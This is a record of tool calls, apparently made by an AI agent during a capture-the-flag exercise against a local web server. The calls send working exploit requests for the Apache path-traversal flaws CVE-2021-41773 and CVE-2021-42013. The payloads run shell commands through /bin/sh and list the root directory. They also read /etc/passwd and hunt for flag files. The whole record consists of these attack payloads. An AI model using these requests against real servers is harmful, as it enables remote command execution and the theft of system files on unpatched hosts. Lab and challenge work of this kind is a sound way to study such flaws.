# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"cgi_rce_sh","params":{"body":"echo Content-Type: text/plain; echo; id; ls /; cat /flag* /tmp/flag* 2\u003e/dev/null; find / -maxdepth 3 -name 'flag*' 2\u003e/dev/null","max-body-size":4096,"method":"POST","packet":"POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32829\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 158\r\n\r\necho Content-Type: text/plain; echo; id; ls /; cat /flag* /tmp/flag* 2\u003e/dev/null; find / -maxdepth 3 -name 'flag*' 2\u003e/dev/null","timeout":15},"reason":"尝试 CVE-2021-41773 CGI RCE 执行命令","tool_name":"do_http_request"},{"identifier":"cve_42013_double","params":{"fuzztag":true,"max-body-size":2048,"max-requests":4,"url":"http://127.0.0.1:32829{{params(path)}}","variables":{"path":["/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd","/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh","/icons/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"]}},"reason":"尝试 CVE-2021-42013 双重编码绕过","tool_name":"do_http_request"}],"identifier":"cgi_rce_attempt"}
```

